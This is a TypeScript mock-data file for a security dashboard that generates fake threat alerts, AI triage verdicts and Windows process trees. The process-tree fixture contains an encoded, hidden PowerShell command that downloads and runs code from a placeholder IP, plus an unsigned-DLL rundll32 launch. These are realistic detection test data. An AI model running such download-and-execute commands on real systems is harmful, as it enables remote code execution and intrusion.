/**
 * Detect › Threat detections dummy data. Ids THR-1001… match the Respond › Cases mocks
 * (same title / severity / organization for THR-1001…1036), hosts are ast-001… assets.
 */
import type { Severity } from '../types'
import { assetNames, analysts, casesSeed, threats as caseThreats } from '../respond/casesData'

export type ThreatStatus = 'new' | 'in_progress' | 'resolved' | 'ignored' | 'closed'
export type AiReview = 'awaiting' | 'held' | 'monitoring' | 'decided'
export type Disposition = 'Confirmed Incident' | 'False Positive' | 'Benign' | 'Expected-Authorized' | 'Escalated'
export type DetectionType = 'Cognna Detect Threat' | 'Cognna Threat Intelligence' | 'Custom Detection'

export const threatStatusMeta: Record<ThreatStatus, { label: string; tone: 'blue' | 'green' | 'gray' }> = {
  new: { label: 'New', tone: 'blue' },
  in_progress: { label: 'In Progress', tone: 'blue' },
  resolved: { label: 'Resolved', tone: 'green' },
  ignored: { label: 'Ignored', tone: 'gray' },
  closed: { label: 'Closed', tone: 'gray' },
}
export const threatStatuses = Object.keys(threatStatusMeta) as ThreatStatus[]
export const threatTags = ['False Positive', 'Testing', 'True Positive', 'Need Further Investigation', 'Duplicate', 'Penetration Test']
export const severityLabel: Record<Severity, string> = { critical: 'Critical', high: 'High', medium: 'Medium', low: 'Low', info: 'Info' }

export interface MitreStep {
  tactic: string
  tacticId: string
  technique: string
  techniqueId: string
  sub?: string
  subId?: string
}

export interface AiVerdict {
  review: AiReview
  disposition: Disposition
  action: 'Create case' | 'Monitor' | 'Close' | 'Hold'
  confidence: 'High' | 'Medium' | 'Low'
  confidencePct: number
  text: string
  from?: Severity
  to?: Severity
  owner: string
  feedback?: 'up' | 'down'
  override?: { disposition: string; action: string; reason: string; by: string; at: string }
}

export interface ProcessNode {
  pid: number
  ppid: number
  name: string
  path: string
  cmd: string
  user: string
  start: string
  end?: string
  hash: string
  signer: string
  alert?: boolean
  unsigned?: boolean
  earlier?: boolean
}

export interface Threat {
  id: string
  title: string
  severity: Severity
  status: ThreatStatus
  timestamp: string
  hostId: string
  host: string
  assetIp: string
  hostType: 'Web server' | 'Database' | 'Windows server' | 'Linux server'
  category: 'Web' | 'Endpoint' | 'Network' | 'Identity' | 'Cloud'
  cases: string[]
  org: string
  detectionType: DetectionType
  detectionSource: 'Scheduled Hunt' | 'Real-time rule' | 'Threat feed match'
  tags: string[]
  mitre: MitreStep[]
  riskScore: number
  country: string
  description: string
  ai: AiVerdict | null
  aiSummary: string | null
  falsePositive: { by: string; at: string; reason: string; previous: Severity } | null
  sourceIp: string
  destIp: string
  user: string
  fields: { label: string; value: string; kind?: 'date' | 'host' | 'severity' | 'mono' }[]
  process: ProcessNode[] | null
}

const now = Date.now()
const H = 3600_000

const mitreCatalog: MitreStep[] = [
  { tactic: 'Persistence', tacticId: 'TA0003', technique: 'Event Triggered Execution', techniqueId: 'T1546', sub: 'Component Object Model Hijacking', subId: 'T1546.015' },
  { tactic: 'Credential Access', tacticId: 'TA0006', technique: 'OS Credential Dumping', techniqueId: 'T1003', sub: 'LSASS Memory', subId: 'T1003.001' },
  { tactic: 'Command & Control', tacticId: 'TA0011', technique: 'Application Layer Protocol', techniqueId: 'T1071', sub: 'Web Protocols', subId: 'T1071.001' },
  { tactic: 'Execution', tacticId: 'TA0002', technique: 'Command and Scripting Interpreter', techniqueId: 'T1059', sub: 'PowerShell', subId: 'T1059.001' },
  { tactic: 'Initial Access', tacticId: 'TA0001', technique: 'Valid Accounts', techniqueId: 'T1078', sub: 'Domain Accounts', subId: 'T1078.002' },
  { tactic: 'Defense Evasion', tacticId: 'TA0005', technique: 'Impair Defenses', techniqueId: 'T1562', sub: 'Disable or Modify Tools', subId: 'T1562.001' },
  { tactic: 'Privilege Escalation', tacticId: 'TA0004', technique: 'Abuse Elevation Control Mechanism', techniqueId: 'T1548', sub: 'Bypass User Account Control', subId: 'T1548.002' },
  { tactic: 'Exfiltration', tacticId: 'TA0010', technique: 'Exfiltration Over Alternative Protocol', techniqueId: 'T1048' },
]

const extraTitles: [string, Severity, string][] = [
  ['Ransomware pre-deployment activity on FIN-SRV-02', 'critical', 'Endpoint'],
  ['Kerberoasting attempt on svc-backup', 'high', 'Identity'],
  ['Mass file encryption on HR share', 'high', 'Endpoint'],
  ['Data exfiltration over DNS', 'high', 'Network'],
]

const countries = ['Brazil', 'Russia', 'China', 'United States of America', 'Iran', 'Netherlands', 'Germany', 'India', 'Nigeria', 'Romania']
const hostTypes: Threat['hostType'][] = ['Web server', 'Database', 'Windows server', 'Linux server']
const sourceToCategory: Record<string, Threat['category']> = { Endpoint: 'Endpoint', Identity: 'Identity', Network: 'Network', Cloud: 'Cloud', Email: 'Web', Web: 'Web' }
const statusCycle: ThreatStatus[] = ['new', 'in_progress', 'new', 'closed', 'resolved', 'in_progress', 'ignored', 'new']
const dispositions: Disposition[] = ['Confirmed Incident', 'False Positive', 'Benign', 'Escalated', 'Expected-Authorized']
const reviews: AiReview[] = ['awaiting', 'awaiting', 'held', 'monitoring', 'decided', 'awaiting']
const people = analysts.slice(0, 5).map((a) => a.name)

export function hostName(i: number) {
  const id = `ast-${String((i % 40) + 1).padStart(3, '0')}`
  return { id, name: assetNames[id] ?? `WIN-${['FIN', 'HR', 'OPS', 'SRV', 'WEB'][i % 5]}-${String(100 + ((i * 37) % 900)).padStart(3, '0')}` }
}

function processChain(user: string, start: number, long: boolean): ProcessNode[] {
  const t = (m: number) => new Date(start - (12 - m) * 60_000).toISOString()
  const base: Omit<ProcessNode, 'pid' | 'ppid'>[] = [
    { name: 'System', path: 'System', cmd: 'System', user: 'NT AUTHORITY\\SYSTEM', start: t(-2000), hash: 'n/a', signer: 'Microsoft Windows · Signed', earlier: true },
    { name: 'smss.exe', path: 'C:\\Windows\\System32\\smss.exe', cmd: '\\SystemRoot\\System32\\smss.exe', user: 'NT AUTHORITY\\SYSTEM', start: t(-1990), hash: '1f3b6e2c9a0d44e1b7c5a2f19d8e0c3b7a6f5e4d3c2b1a09f8e7d6c5b4a39281', signer: 'Microsoft Windows · Signed', earlier: true },
    { name: 'winlogon.exe', path: 'C:\\Windows\\System32\\winlogon.exe', cmd: 'winlogon.exe', user: 'NT AUTHORITY\\SYSTEM', start: t(-1500), hash: '6a0d2b7c4e9f1a3b5c7d9e0f2a4b6c8d0e1f3a5b7c9d1e3f5a7b9c1d3e5f7a90', signer: 'Microsoft Windows · Signed' },
    { name: 'userinit.exe', path: 'C:\\Windows\\system32\\userinit.exe', cmd: 'C:\\Windows\\system32\\userinit.exe', user, start: t(-200), end: t(-199), hash: '0c9e8d7f6a5b4c3d2e1f0a9b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d', signer: 'Microsoft Windows · Signed' },
    { name: 'explorer.exe', path: 'C:\\Windows\\Explorer.EXE', cmd: 'C:\\Windows\\Explorer.EXE', user, start: t(-199), hash: 'a7b6c5d4e3f2a1b0c9d8e7f6a5b4c3d2e1f0a9b8c7d6e5f4a3b2c1d0e9f8a7b6', signer: 'Microsoft Windows · Signed' },
    { name: 'winword.exe', path: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE', cmd: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\Public\\Invoice_4471.docm"', user, start: t(0), hash: 'b8c7d6e5f4a3b2c1d0e9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c3d2e1f0a9b8c7', signer: 'Microsoft Corporation · Signed' },
  ]
  const middle: Omit<ProcessNode, 'pid' | 'ppid'>[] = long
    ? Array.from({ length: 13 }, (_, i) => ({
        name: i % 2 ? 'conhost.exe' : 'cmd.exe',
        path: i % 2 ? 'C:\\Windows\\System32\\conhost.exe' : 'C:\\Windows\\system32\\cmd.exe',
        cmd: i % 2 ? 'conhost.exe 0xffffffff -ForceV1' : `C:\\Windows\\system32\\cmd.exe /c call stage${i}.bat`,
        user,
        start: t(1),
        end: t(2),
        hash: 'c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3',
        signer: 'Microsoft Windows · Signed',
      }))
    : []
  const tail: Omit<ProcessNode, 'pid' | 'ppid'>[] = [
    { name: 'cmd.exe', path: 'C:\\Windows\\system32\\cmd.exe', cmd: 'C:\\Windows\\system32\\cmd.exe /c powershell -nop -w hidden -ep bypass -enc SQBFAFgA', user, start: t(3), end: t(4), hash: 'd5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b9c8d7e6f5a4b3c2d1e0f9a8b7c6d5e4', signer: 'Microsoft Windows · Signed' },
    { name: 'powershell.exe', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', cmd: 'powershell -nop -w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADcALwBhACcAKQA=', user, start: t(4), hash: 'de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c', signer: 'Microsoft Windows · Signed' },
    { name: 'rundll32.exe', path: 'C:\\Windows\\System32\\rundll32.exe', cmd: 'rundll32.exe C:\\Users\\Public\\AppData\\Local\\Temp\\upd4471.dll,DllRegisterServer', user, start: t(5), hash: '9f2b5c1e0d7a4b8e3c6f1a2d5e8b7c4a0f3e6d9c2b5a8e1d4c7f0a3b6e9d2c5f', signer: 'Not signed', alert: true, unsigned: true },
  ]
  const pids = [...base, ...middle, ...tail].map((_, i) => 4 + i * 52 + ((i * 7) % 11) * 100)
  return [...base, ...middle, ...tail].map((p, i) => ({ ...p, pid: pids[i], ppid: i === 0 ? 0 : pids[i - 1] }))
}

function build(): Threat[] {
  const list: Threat[] = []
  for (let i = 0; i < 40; i++) {
    const ref = caseThreats[i]
    const extra = extraTitles[(i - caseThreats.length) % extraTitles.length]
    const title = ref?.title ?? extra[0]
    const severity: Severity = ref?.severity ?? extra[1]
    const category = sourceToCategory[ref?.source ?? extra[2]] ?? 'Endpoint'
    const org = ref?.org ?? ['Nexus Financial', 'Najd Energy', 'Gulf Retail', 'Nimbus Health'][i % 4]
    const host = hostName(i)
    const hours = i * i * 0.35 + i * 1.5 + 0.4
    const ts = now - hours * H
    const user = `ACMEFIN\\${['s.alharbi', 'svc-fin-app', 'm.rami', 'l.haddad', 'o.khalid'][i % 5]}`
    const detectionType: DetectionType = i % 5 === 2 ? 'Cognna Threat Intelligence' : i % 7 === 4 ? 'Custom Detection' : 'Cognna Detect Threat'
    const status = statusCycle[i % statusCycle.length]
    const mitre = detectionType === 'Cognna Threat Intelligence' ? [] : [mitreCatalog[i % mitreCatalog.length], ...(i % 3 === 0 ? [mitreCatalog[(i + 3) % mitreCatalog.length]] : [])]
    const hasAi = i % 4 !== 3
    const disp = dispositions[i % dispositions.length]
    const fp = i % 11 === 1
    // Cases that really include this threat (Respond › Cases mock), so both directions resolve.
    const cases = casesSeed.filter((c) => c.threats.includes(`THR-${1001 + i}`)).map((c) => c.id)
    const destIp = `198.51.100.${(i * 13) % 250 + 3}`
    const sourceIp = `10.${4 + (i % 3)}.${(i * 7) % 200}.${(i * 11) % 250 + 2}`
    const assetIp = `192.168.1.${(i * 3) % 50 + 3}`
    list.push({
      id: `THR-${1001 + i}`,
      title,
      severity: fp ? 'low' : severity,
      status: fp ? 'closed' : status,
      timestamp: new Date(ts).toISOString(),
      hostId: host.id,
      host: host.name,
      assetIp,
      hostType: hostTypes[i % 4],
      category,
      cases,
      org,
      detectionType,
      detectionSource: i % 3 === 0 ? 'Scheduled Hunt' : i % 3 === 1 ? 'Real-time rule' : 'Threat feed match',
      tags: fp ? ['False Positive'] : i % 6 === 0 ? ['True Positive', 'Duplicate'] : i % 6 === 3 ? ['Duplicate', 'Testing', 'Need Further Investigation', 'Penetration Test'] : i % 6 === 4 ? ['Penetration Test'] : [],
      mitre,
      riskScore: { critical: 82, high: 64, medium: 47, low: 21, info: 8 }[severity] + ((i * 7) % 15),
      country: countries[i % countries.length],
      description:
        detectionType === 'Cognna Threat Intelligence'
          ? 'This rule is triggered when the logs indicate a connection to an IP address that is blacklisted by CTI.'
          : `Cognna detected “${title}” on ${host.name}. The activity matches a known attacker technique and needs review.`,
      ai: hasAi
        ? {
            review: reviews[i % reviews.length],
            disposition: fp ? 'False Positive' : disp,
            action: disp === 'Confirmed Incident' || disp === 'Escalated' ? 'Create case' : disp === 'False Positive' ? 'Close' : 'Monitor',
            confidence: i % 3 === 0 ? 'High' : i % 3 === 1 ? 'Medium' : 'High',
            confidencePct: 70 + ((i * 7) % 28),
            text: `A process running as svc-fin-app (procdump64.exe) read LSASS memory on ${host.name} at 08:12 UTC, 3 minutes after an interactive sign-in from an address this account has never used. The dump file was written to C:\\Users\\Public and then deleted. We recommend isolating the host and resetting the svc-fin-app credentials.`,
            from: disp === 'False Positive' || disp === 'Benign' ? 'high' : undefined,
            to: disp === 'False Positive' || disp === 'Benign' ? 'low' : undefined,
            owner: i % 2 ? 'Ahmed Sami' : people[i % people.length],
          }
        : null,
      aiSummary: i % 3 === 0 ? `A ${severityLabel[severity].toLowerCase()} ${category.toLowerCase()} alert, THR-${1001 + i}, was triggered on ${host.name}: ${title.toLowerCase()}. The account ${user.split('\\')[1]} had never signed in from this address; isolate the host and reset its credentials.` : null,
      falsePositive: fp ? { by: 'Sara Al-Qahtani', at: new Date(ts + 0.4 * H).toISOString(), reason: 'Approved internal penetration test on ' + host.name + '.', previous: severity } : null,
      sourceIp,
      destIp,
      user,
      fields: [
        { label: 'Alert ID', value: `alert_siem_${String(i + 1).padStart(3, '0')}`, kind: 'mono' },
        { label: 'Affected Host', value: host.name, kind: 'host' },
        { label: 'Source IP', value: sourceIp },
        { label: 'Destination IP', value: destIp },
        { label: 'Endpoint', value: assetIp },
        { label: 'Process Tree', value: 'explorer.exe › winword.exe › powershell.exe' },
        { label: 'Rule type', value: ['Hash', 'Behavior', 'IOC', 'Correlation'][i % 4] },
        { label: 'File Path', value: i % 2 ? 'C:\\Windows\\System32\\svchost.exe' : '/usr/bin/sudo' },
        { label: 'File Hash SHA2', value: '9f2b5c1e0d7a4b8e3c6f1a2d5e8b7c4a0f3e6d9c', kind: 'mono' },
        { label: 'File Size', value: `${240 + i} KB` },
        { label: 'Severity', value: severity, kind: 'severity' },
        { label: 'Last access time', value: new Date(ts - 2 * H).toISOString(), kind: 'date' },
        { label: 'File modification time', value: new Date(ts - 3 * H).toISOString(), kind: 'date' },
        { label: 'File creation time', value: new Date(ts - 30 * H).toISOString(), kind: 'date' },
      ],
      process: category === 'Endpoint' ? processChain(user, ts, i % 4 === 0) : null,
    })
  }
  return list
}

export const threats: Threat[] = build()

/** Raw alert fields (Alert details tab). */
export function alertFields(t: Threat): { label: string; value: string; kind?: 'date' | 'host' | 'severity' }[] {
  const ts = new Date(t.timestamp).getTime()
  return [
    { label: 'Affected Host', value: t.host, kind: 'host' },
    { label: 'Alert Name', value: t.title },
    { label: 'Timestamp', value: t.timestamp, kind: 'date' },
    { label: 'Date Created', value: t.timestamp, kind: 'date' },
    { label: 'Organization name', value: t.org },
    { label: 'Severity', value: t.severity, kind: 'severity' },
    { label: 'Group ID', value: String(1000 + (ts % 97)) },
    { label: 'Group Name', value: 'fin-admins' },
    { label: 'Host OS', value: t.hostType === 'Linux server' ? 'Linux' : 'Windows Server 2022' },
    { label: 'Parent Process', value: t.hostType === 'Linux server' ? 'bash' : 'explorer.exe' },
    { label: 'User', value: t.user },
    { label: 'Source IP', value: t.sourceIp },
    { label: 'Destination IP', value: t.destIp },
    { label: 'File Created', value: new Date(ts - 30 * H).toISOString(), kind: 'date' },
    { label: 'File Accessed', value: new Date(ts - 2 * H).toISOString(), kind: 'date' },
    { label: 'File Mtime', value: new Date(ts - 3 * H).toISOString(), kind: 'date' },
    { label: 'File Path', value: t.hostType === 'Linux server' ? '/usr/bin/sudo' : 'C:\\Windows\\System32\\svchost.exe' },
    { label: 'File Size', value: '248 KB' },
    { label: 'Rule Name', value: t.title.toUpperCase().replace(/[^A-Z0-9]+/g, '_').slice(0, 32) },
  ]
}

export interface SavedView {
  id: string
  name: string
  columns: string[]
  filters: Record<string, string[]>
}

export const defaultColumns = ['id', 'timestamp', 'severity', 'host', 'category', 'cases', 'org', 'detectionType', 'tags', 'tactic', 'status']

export const savedViews: SavedView[] = [
  { id: 'v-1', name: 'High and critical · Finance', columns: ['id', 'title', 'severity', 'host', 'detectionType', 'status'], filters: { severity: ['Critical', 'High'], org: ['Nexus Financial'] } },
]

export const prioritizedIds = () =>
  threats
    .filter((t) => (t.severity === 'critical' || t.severity === 'high') && t.status !== 'closed' && t.status !== 'resolved')
    .sort((a, b) => b.riskScore - a.riskScore)
    .map((t) => t.id)
